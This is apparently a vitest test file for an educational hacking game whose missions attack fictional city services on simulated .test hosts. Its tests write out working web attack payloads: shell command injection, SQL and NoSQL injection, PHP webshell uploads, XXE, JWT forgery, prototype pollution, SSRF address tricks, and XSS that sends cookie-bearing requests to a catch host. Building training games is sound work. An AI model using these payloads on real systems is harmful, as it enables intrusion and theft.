import { describe, expect, test } from 'vitest';
import { cities, drives, isOpen, kremen, missions, solonets, watch } from '../src/cities';
import { CODE, RUNNABLE } from '../src/ui/dom';
import { run } from '../src/shell/shell';
import { byId, play } from './solutions';

const start = (id: string) => play(byId(id));

/** Clicks through every runnable piece of the texts: nothing in them may be a typo. */
describe('commands in the texts work', () => {
  const codes = (s: string) => s.split(CODE).filter((_, i) => i % 2).filter((c) => RUNNABLE.test(c));
  test.each(missions.flatMap((m) => m.ways ?? []))('way $id: the last hint is the answer', (way) => {
    const m = missions.find((x) => x.ways?.includes(way))!;
    for (const lang of ['en', 'ru'] as const) {
      const g = play(m);
      for (const code of way.hints.flatMap((x) => codes(x[lang]))) run(g, code.startsWith('http:') ? `curl "${code}"` : code);
      // The word list ends with the answer among others, the player sends it alone.
      if (way.id === 'air') run(g, 'curl -d "pass=dragon&at=M-05" http://hub.zaton.test/radio');
      for (const tool of way.tools) expect(g.owns(tool), `${way.id} ${tool} ${lang}`).toBe(true);
    }
  });
  test.each(drives)('$id', (m) => {
    expect(m.known.flatMap((k) => codes(k.en)).length).toBe(m.known.flatMap((k) => codes(k.ru)).length);
    for (const lang of ['en', 'ru'] as const) {
      const g = play(m);
      for (const code of [...m.known, ...m.hints].flatMap((x) => codes(x[lang]))) {
        if (/HEX|TOKEN|ТОКЕН|KEY\b|КЛЮЧ|\.\. \.\.|N\+37|^b64 decode$|\$T$/.test(code)) continue;
        // Naming a host that only answers from the inside is part of the story.
        if (/^http:\/\/ctrl\.lan/.test(code)) continue;
        const line = code.startsWith('http:') ? `curl "${code}"` : code;
        expect(() => run(g, line), `${m.id}: ${line}`).not.toThrow();
      }
      if (m.ways) continue;
      const last = m.hints.at(-1)![lang];
      // Two early missions leave the last step to the player.
      if (!['promotion', 'badge', 'reset'].includes(m.id) && !/KEY\}|КЛЮЧ|\.\. \.\.|N\+37/.test(last)) expect(g.access, `${m.id}: the last hint is the answer (${lang})`).toBe(true);
    }
  });
});

describe('solonets: the front door stays shut', () => {
  test('backup: php is executed, the key is checked', () => {
    const g = start('backup');
    expect(run(g, 'curl http://lights.solonets.test/config.php')).toBe('HTTP 200 OK');
    expect(run(g, 'fuzz @paths curl http://lights.solonets.test/FUZZ')).toContain('config.php.bak');
    expect(run(g, `curl -H "X-Api-Key: x" -d '{"phase":"EW"}' http://lights.solonets.test/api/signals/M-08`)).toContain('401');
  });
  test('header: a foreign address does not help', () => {
    const g = start('header');
    expect(run(g, 'curl -H "X-Forwarded-For: 8.8.8.8" http://office.solonets.test/')).toContain('403');
    expect(run(g, 'curl -H "X-Forwarded-For: 10.20.0.5, 8.8.8.8" http://office.solonets.test/')).toContain('200');
  });
  test('cookie: the guest seat is refused, garbage too', () => {
    const g = start('cookie');
    const phase = 'curl -d "signal=M-07&phase=EW" http://terminal.solonets.test/phase';
    expect(run(g, phase)).toContain('401');
    run(g, 'curl http://terminal.solonets.test/');
    expect(run(g, phase)).toContain('need 5');
    expect(run(g, phase.replace('curl', 'curl -b seat=%%%'))).toContain('400');
    expect(run(g, phase.replace('curl', 'curl -b seat=bnVsbA=='))).toContain('400');
  });
  test('pin: one code out of ten thousand stands out', () => {
    const g = start('pin');
    const out = run(g, 'fuzz 0000..9999 curl -d "pin=FUZZ" http://panel.solonets.test/unlock');
    expect(out).toMatch(/9999 x {2}HTTP 403/);
    expect(out).toContain('7306');
    expect(g.history).toHaveLength(0);
    expect(g.access).toBe(false);
  });
  test('operator: strings do not help, other operators do, forms too', () => {
    const login = (body: string) => run(start('operator'), `curl -d '${body}' http://port.solonets.test/login`);
    expect(login('{"name":"m.vale","pass":""}')).toContain('401');
    expect(login('{"name":"m.vale","pass":{"$foo":1}}')).toContain('unknown operator');
    expect(login('{"name":{"$ne":""},"pass":{"$ne":""}}')).toContain('display');
    for (const pass of ['{"$gt":""}', '{"$regex":"^Kelp"}', '{"$nin":[]}']) {
      expect(login(`{"name":"m.vale","pass":${pass}}`)).toContain('"operator"');
    }
    expect(login('name=m.vale&pass[$ne]=')).toContain('"operator"');
  });
  test('ping: every way to split a command works', () => {
    for (const s of [';', '|', '%26%26', '%0a', '$(', '`']) {
      const g = start('ping');
      const tail = s === '$(' ? ')' : s === '`' ? '`' : '';
      run(g, `curl 'http://tools.solonets.test/ping?host=x${s}signalctl set M-19 NS${tail}'`);
      expect(g.access, s).toBe(true);
    }
    const g = start('ping');
    expect(run(g, 'curl "http://tools.solonets.test/ping?host=cam-04;constructor"')).toContain('not found');
  });
  test('letter: without the dispatcher the address is closed', () => {
    const g = start('letter');
    expect(run(g, 'curl "http://desk.solonets.test/desk/phase?signal=M-26&phase=NS"')).toContain('401');
    // An unencoded & belongs to the form, not to the link.
    expect(run(g, 'curl -d "text=a&link=http://desk.solonets.test/desk/phase?signal=M-26&phase=NS" http://desk.solonets.test/report')).toContain(
      '400 Bad Request',
    );
    expect(g.access).toBe(false);
  });
  test('weak key: none and a wrong key are refused', () => {
    const g = start('weak-key');
    for (const sign of [`'{"alg":"none"}' '{"role":"operator"}'`, `'{"alg":"HS256"}' '{"role":"operator"}' harbour`]) {
      run(g, `T=$(jwt sign ${sign})`);
      expect(run(g, `curl -X POST -H "Authorization: Bearer $T" http://pass.solonets.test/signals/M-01`)).toContain('401');
    }
  });
  test('prototype: a plain field lands in the settings, and the page is not polluted', () => {
    const g = start('prototype');
    const patch = (b: string) => run(g, `curl -X PATCH -d '${b}' http://hub.solonets.test/settings`);
    const light = () => run(g, `curl -d '{"phase":"NS"}' http://hub.solonets.test/signals/M-07`);
    patch('{"operator":true,"constructor":{"prototype":{"operator":true}}}');
    expect(light()).toContain('403');
    patch('{"__proto__":{"__proto__":{"evil":1},"operator":true}}');
    expect(light()).toContain('200');
    expect(({} as Record<string, unknown>).operator).toBeUndefined();
    expect(({} as Record<string, unknown>).evil).toBeUndefined();
    // The next attempt starts clean.
    expect(run(start('prototype'), `curl -d '{"phase":"NS"}' http://hub.solonets.test/signals/M-07`)).toContain('403');
  });
});

describe('kremen: one link is not enough', () => {
  test('detour: the inner host is refused by name, a single encoding loses the phase', () => {
    const g = start('detour');
    const preview = 'curl "http://board.kremen.test/preview?url=';
    expect(run(g, `${preview}http://ctrl.lan/set?node=M-07%26phase=EW"`)).toContain('403');
    expect(run(g, `${preview}http://timetable.kremen.test/go?to=http://ctrl.lan/set?node=M-07%26phase=EW"`)).toContain('400');
    expect(run(g, `${preview}http://timetable.kremen.test/go?to=http://timetable.kremen.test/go?to=x"`)).toMatch(/502|508/);
    expect(g.access).toBe(false);
  });
  test('directory: the code step cannot be skipped', () => {
    const g = start('directory');
    const post = (body: string, path: string) => run(g, `curl -d "${body}" http://desk.kremen.test${path}`);
    expect(post('code=582', '/code')).toContain('401');
    expect(post('user=lobby&pass=lobby', '/login')).toContain('403');
    expect(post('user=g.stone&pass=granite-under-us', '/login')).toContain('200');
    expect(post('signal=M-01&phase=NS', '/phase')).toContain('401');
    expect(run(g, `curl "http://book.kremen.test/search?name=x' UNION SELECT name, sql FROM sqlite_master --"`)).toContain('accounts');
  });
  test('timetable: the key alone is not enough', () => {
    const g = start('timetable');
    expect(
      run(g, `curl -H "X-Api-Key: krm-ore-9120" -d '{"phase":"EW"}' http://signals.kremen.test/signals/M-30`),
    ).toContain('inner network');
    expect(run(g, `curl -d '<route><name>x</route>' http://import.kremen.test/routes`)).toContain('app.conf');
    expect(run(g, `curl -d '<!DOCTYPE r [<!ENTITY a "5">]><route><name>Bus &a;</name></route>' http://import.kremen.test/routes`)).toContain('Bus 5');
  });
  test('reset: a wrong guess burns the code, strangers stay strangers', () => {
    const g = start('reset');
    const post = (body: string, path: string) => run(g, `curl -d "${body}" http://login.kremen.test${path}`);
    expect(run(g, 'curl http://repair.kremen.test/tickets/117')).toContain('401');
    post('login=l.flint', '/forgot');
    expect(post('login=l.flint&code=1&pass=x', '/reset')).toContain('403');
    expect(post('login=l.flint&code=41287&pass=x', '/reset')).toContain('403');
    expect(post('login=constructor&pass=x', '/login')).toContain('404');
    post('login=temp.14&pass=temp.14', '/login');
    expect(post('signal=M-26&phase=NS', '/phase')).toContain('need operator');
  });
  test('keystream: a plain frame is noise, the journal is closed', () => {
    const g = start('keystream');
    expect(run(g, 'bus send $(echo a5 0c 10 02 $(crc a5 0c 10 02))')).toContain('dropped');
    expect(run(g, 'curl http://plough.kremen.test/journal')).toContain('403');
    for (const p of ['./journal', '/journal', 'x/../journal', '%6aournal']) {
      expect(run(g, `curl http://plough.kremen.test/${p}`), p).toContain('frame');
    }
  });
  test('main board: each step alone is refused', () => {
    const g = start('main-board');
    const light = () => run(g, `curl -H "Authorization: Bearer $T" -d '{"phase":"EW"}' http://main.kremen.test/signals/M-29`);
    run(g, `T=$(jwt sign '{"alg":"HS256","kid":"nope"}' '{"role":"operator"}' x)`);
    expect(light()).toContain('/srv/keys/nope');
    run(g, `T=$(jwt sign '{"alg":"HS256","kid":"../static/motto.txt"}' '{"role":"operator"}' 'Stone keeps its word')`);
    expect(light()).toContain('not in your areas');
    expect(run(g, 'curl http://main.kremen.test/static/../keys/night.key')).toContain('404');
  });
});

describe('polyn: the front door stays shut', () => {
  test('windows: nothing without an application, and the permit is looked up', () => {
    const g = start('windows');
    const post = (path: string, body: string) => run(g, `curl -d "${body}" http://permit.polyn.test${path}`);
    expect(post('/collect', 'number=1')).toContain('404');
    post('/apply', 'name=me');
    expect(post('/pay', 'number=1&amount=5000')).toContain('402');
    for (const permit of ['P-1', 'P-0', 'P--1', '1', '']) expect(post('/lights', `permit=${permit}&signal=M-07&phase=EW`)).toContain('403');
  });
  test('signboard: only the end of the name decides what runs', () => {
    const g = start('signboard');
    const send = (name: string, data = `<?php system('signalctl set M-25 NS'); ?>`) => run(g, `curl -d "name=${name}&data=${data}" http://shops.polyn.test/upload`);
    expect(send('x.php')).toContain('400');
    expect(send('../x.png.php')).toContain('400');
    send('x.png');
    expect(run(g, 'curl http://shops.polyn.test/photos/x.png')).toContain('<?php');
    expect(g.access).toBe(false);
    for (const name of ['a.jpg.php', 'b.PNG.pHp', 'c.gif.phtml']) {
      const own = start('signboard');
      run(own, `curl -d "name=${name}&data=<?= system('signalctl set M-25 NS') ?>" http://shops.polyn.test/upload`);
      run(own, `curl http://shops.polyn.test/photos/${name}`);
      expect(own.access, name).toBe(true);
    }
  });
  test('change: honest sums cost money, strange ones are refused', () => {
    const g = start('change');
    const swap = (coins: string) => run(g, `curl -d "coins=${coins}" http://toll.polyn.test/exchange`);
    for (const c of ['1', '0.01', '0.29']) expect(swap(c), c).toContain('402');
    for (const c of ['-1', '1e-3', 'NaN', '', '.']) expect(swap(c), c).toContain('400');
    expect(swap('0.004')).toContain('"received": "0.00"');
    expect(run(g, 'curl -X POST http://toll.polyn.test/pass')).toContain('402');
    expect(run(g, 'curl -d "signal=M-06&phase=NS" http://toll.polyn.test/lights')).toContain('401');
  });
  test('guest: without cookies the page reads nothing of value, and the browser guards the rest', () => {
    const g = start('guest');
    const trap = (js: string) => {
      run(g, `curl -d 'name=t&html=<script>${js}</script>' http://pages.test/new`);
      run(g, 'curl -d "link=http://pages.test/t" http://api.polyn.test/feedback');
      return run(g, 'curl http://catch.test/').split('\n\n').at(-1)!;
    };
    expect(trap('fetch("http://api.polyn.test/me")')).toContain('401');
    expect(trap('fetch("http://api.polyn.test/",{credentials:"include"})')).toContain('blocked by the browser');
    expect(trap(`fetch('http://api.polyn.test/me', { credentials: 'include' })`.replaceAll("'", '`'))).not.toContain('steppe-');
    expect(trap('fetch("http://api.polyn.test/me", { method: "GET", credentials: "include" })')).toContain('steppe-');
  });
  test('plan: a poisoned copy of another address reaches nobody', () => {
    const g = start('plan');
    const plan = (tail: string, more = '') => run(g, `curl -i -H "X-Forwarded-Host: catch.test" ${more} http://plan.polyn.test/today${tail}`);
    expect(plan('')).toContain('x-cache: HIT');
    expect(plan('?try=1')).toContain('http://catch.test/report');
    run(g, 'curl -X POST http://plan.polyn.test/wake');
    expect(run(g, 'curl http://catch.test/')).toContain('empty');
    plan('', '-H "Cache-Control: no-cache"');
    run(g, 'curl -X POST http://plan.polyn.test/wake');
    expect(run(g, 'curl http://catch.test/')).toContain('cabinet-');
  });
  test('customs: strangers, scripts for the server and a page with a dull name do not help', () => {
    const g = start('customs');
    const js = '<script>fetch("http://customs.polyn.test/me",{credentials:"include"})</script>';
    for (const name of ['a.php', 'a.php.html']) expect(run(g, `curl -d 'name=${name}&data=${js}' http://papers.polyn.test/upload`)).toContain('400');
    expect(run(g, 'curl -i -H "Origin: http://papers.polyn.test.evil.test" http://customs.polyn.test/me')).not.toContain('allow-origin');
    run(g, `curl -d 'name=a.pdf&data=${js}' http://papers.polyn.test/upload`);
    run(g, 'curl -d "name=a.pdf" http://papers.polyn.test/check');
    expect(run(g, 'curl http://catch.test/')).toContain('Nothing yet');
  });
});

test('a city opens after five missions of the one before, and stays open', () => {
  const after = (ids: string[]) => cities.filter((c) => c !== watch).map((c) => isOpen(c, (id) => ids.includes(id)));
  const ids = missions.map((m) => m.id);
  expect(after([])).toEqual([true, false, false, false, false, false, false, false, false]);
  expect(after(ids.slice(0, 4))).toEqual([true, false, false, false, false, false, false, false, false]);
  expect(after(ids.slice(0, 5))).toEqual([true, true, false, false, false, false, false, false, false]);
  expect(after(solonets.missions.slice(0, 5).map((m) => m.id))).toEqual([true, true, true, true, false, true, false, false, false]);
  // Zlatov has eight missions: five of them are enough.
  const zlatov = cities.find((c) => c.id === 'zlatov')!;
  expect(after(zlatov.missions.slice(0, 4).map((m) => m.id)).at(-5)).toBe(false);
  expect(after(zlatov.missions.slice(0, 5).map((m) => m.id)).at(-5)).toBe(true);
  // The other side waits for the first city only.
  expect(isOpen(watch, (id) => ids.slice(0, 4).includes(id))).toBe(false);
  expect(isOpen(watch, (id) => ids.slice(0, 5).includes(id))).toBe(true);
  // The old town comes after the steppe.
  const polyn = cities.find((c) => c.id === 'polyn')!;
  expect(after(polyn.missions.slice(0, 5).map((m) => m.id)).at(-2)).toBe(true);
  // And the big city after the old one.
  const yasen = cities.find((c) => c.id === 'yasen')!;
  expect(after(yasen.missions.slice(0, 4).map((m) => m.id)).at(-1)).toBe(false);
  expect(after(yasen.missions.slice(0, 5).map((m) => m.id)).at(-1)).toBe(true);
  // Solonets opens both the mountains and the capital.
  expect(after([kremen.missions[0].id])).toEqual([true, false, true, false, false, false, false, false, false]);
});

describe('yasen: the front door stays shut', () => {
  test('list: one after another only counts once, letters are filtered, and every spelling of the number works', () => {
    const g = start('list');
    for (let i = 0; i < 4; i++) run(g, 'curl -d "neighbour=zina" http://yard.yasen.test/vouch');
    expect(run(g, 'curl -d "post=K2" http://yard.yasen.test/lower')).toContain('1 of 3');
    const check = (url: string) => run(start('list'), `curl "http://wall.yasen.test/check?url=${url}/loop?camera=C1"`);
    for (const url of ['http://10.20.0.5', 'http://recorder.lan', 'http://RECORDER.LAN']) expect(check(url)).toContain('not for visitors');
    for (const url of ['http://169082886', 'http://cam-1.pub', 'nonsense']) expect(check(url)).not.toContain('200');
    for (const url of ['http://169082885', 'http://0x0a140005', 'http://0xa.20.0.5', 'http://012.20.0.5']) expect(check(url), url).toContain('200');
  });
  test('bread: the clock and the code are checked', () => {
    const g = start('bread');
    const open = (pass: string, time: string) => run(g, `curl -d '{"pass":"${pass}","post":"K3","time":"${time}"}' http://posts.yasen.test/open`);
    for (const time of ['05:59', '10:00', '22:40']) expect(open('BREAD-7', time)).toContain('403');
    for (const time of ['', '25:00', '7:15']) expect(open('BREAD-7', time)).toContain('400');
    expect(open('BREAD-8', '07:00')).toContain('403');
    expect(run(g, 'curl -d "order=Y3:side&code=207" http://depot.yasen.test/orders')).toContain('403');
    expect(run(g, 'curl -d "order=Y3:straight&code=207" http://depot.yasen.test/orders')).toContain('200');
    expect(run(g, 'fuzz 000..999 curl "http://depot.yasen.test/check?order=Y3:side&code=FUZZ"')).toContain('618');
    expect(g.access).toBe(false);
  });
  test('blind-spots: the proxy knows only GET, and a command alone does nothing', () => {
    const g = start('blind-spots');
    expect(run(g, 'curl -X POST http://tram.yasen.test/points/Y1')).toContain('403');
    expect(run(g, 'curl -X POST -H "X-HTTP-Method-Override: POST" http://tram.yasen.test/points/Y1')).toContain('403');
    expect(run(g, 'curl http://clips.yasen.test/export?camera=C1')).toContain('30 s from');
    expect(run(g, 'curl "http://clips.yasen.test/export?camera=x;constructor"')).toContain('not found');
    expect(g.access).toBe(false);
  });
  test('night-badge: a seal is good for its own words only', () => {
    const g = start('night-badge');
    const seal = (body: string) => /"seal": "(\w+)"/.exec(run(g, `curl -d "${body}" http://till.yasen.test/receipt`))?.[1];
    const post = (badge: string, s?: string) => run(g, `curl -d "badge=${badge}&seal=${s}&post=K1" http://hub.yasen.test/posts`);
    expect(post('night', seal('shop=bakery&goods=bun'))).toContain('403');
    expect(post('day', seal('shop=badge&goods=day'))).toContain('tonight');
    expect(seal('shop=&goods=night')).toBeUndefined();
    expect(run(g, 'curl http://hub.yasen.test/constructor')).toContain('404');
    expect(g.access).toBe(false);
  });
});

describe('gromada: the front door stays shut', () => {
  test('bonus: twenty points are not gold, and a small purchase does not help', () => {
    const g = start('bonus');
    const green = 'curl -d "signal=M-08&phase=EW" http://club.gromada.test/green';
    expect(run(g, green)).toContain('you have 20');
    expect(run(g, 'curl -d "item=wash" http://club.gromada.test/spend')).toContain('"points": 5');
    expect(run(g, green)).toContain('403');
    expect(run(g, 'curl -d "item=__proto__" http://club.gromada.test/spend')).toContain('400');
    expect(run(g, 'curl -d "item=wash" http://club.gromada.test/spend')).toContain('65526');
    expect(g.access).toBe(false);
  });
  test('greeting: the word alone is only a greeting', () => {
    const g = start('greeting');
    expect(run(g, 'curl -d "text=GREEN M-10 NS" http://radio.gromada.test/greet')).toContain('> SAY GREEN M-10 NS');
    expect(g.access).toBe(false);
    // The roundabout has no light at all.
    expect(run(g, 'curl -d "text=x%0D%0AGREEN M-25 NS" http://radio.gromada.test/greet')).toContain('no such light');
    expect(g.access).toBe(false);
  });
  test('uniform: a password that is not the hash, and a hash that is not in the list', () => {
    const g = start('uniform');
    expect(run(g, 'curl -d "user=night&pass=1234" http://staff.gromada.test/login')).toContain('401');
    expect(run(g, 'curl -d "user=toString&pass=" http://staff.gromada.test/login')).toContain('401');
    expect(run(g, 'curl -d "signal=M-26&phase=NS" http://staff.gromada.test/phase')).toContain('401');
    expect(g.access).toBe(false);
  });
  test('spelling: the plain address stays shut, other spellings work', () => {
    const g = start('spelling');
    expect(run(g, 'curl -X POST http://boards.gromada.test/control/boards/T1')).toContain('gatekeeper');
    expect(g.access).toBe(false);
    for (const path of ['/control%2fboards/T1', '//control/boards/../boards/T2']) run(g, `curl -X POST http://boards.gromada.test${path}`);
    expect(g.access).toBe(false);
    expect(run(g, 'curl -X POST http://boards.gromada.test//control/boards/T1')).not.toContain('gatekeeper');
    expect(g.access).toBe(true);
  });
  test('queue: staff only, a wrong sum is refused, and the rules decide', () => {
    const g = start('queue');
    const order = `curl -d '{"to":"M-19"}' http://taxi.gromada.test/orders`;
    expect(run(g, order)).toContain('403');
    run(g, 'curl -d "text=orders = nobody" http://share.gromada.test/');
    expect(run(g, 'curl -d "from=http://share.gromada.test/f/1&sum=00" http://taxi.gromada.test/update')).toContain('409');
    expect(run(g, 'curl -d "from=http://share.gromada.test/f/9&sum=00" http://taxi.gromada.test/update')).toContain('502');
    expect(run(g, order)).toContain('403');
    expect(g.access).toBe(false);
  });
  test('guard: a proper name is read at once, a long one too', () => {
    const g = start('guard');
    const as = (name: string) => run(g, `curl -d "name=${name}&signal=M-14&phase=NS" http://eyes.gromada.test/phase`);
    expect(as('Rook')).toContain('not on the list');
    expect(as('a'.repeat(60))).toContain('not on the list');
    expect(as('aaaa!')).toContain('"steps": 16');
    expect(as(`${'a'.repeat(19)}!`)).toContain('403');
    expect(g.access).toBe(false);
    expect(as(`${'a'.repeat(20)}!`)).not.toContain('403');
    expect(g.access).toBe(true);
  });
  test('first-page: a session of your own stays empty until the operator signs in with it', () => {
    const g = start('first-page');
    expect(run(g, 'curl http://tower.gromada.test/me')).toContain('"key": null');
    expect(run(g, 'curl "http://tower.gromada.test/me?sid=eleven"')).toContain('"session": "eleven"');
    run(g, 'curl -d "link=http://elsewhere.test/me?sid=eleven" http://tower.gromada.test/support');
    run(g, 'curl -d "link=http://tower.gromada.test/me?sid=other" http://tower.gromada.test/support');
    expect(run(g, 'curl "http://tower.gromada.test/me?sid=eleven"')).toContain('"key": null');
    expect(run(g, 'curl -d "bridge=B1" http://tower.gromada.test/bridges')).toContain('401');
    expect(g.access).toBe(false);
  });
});
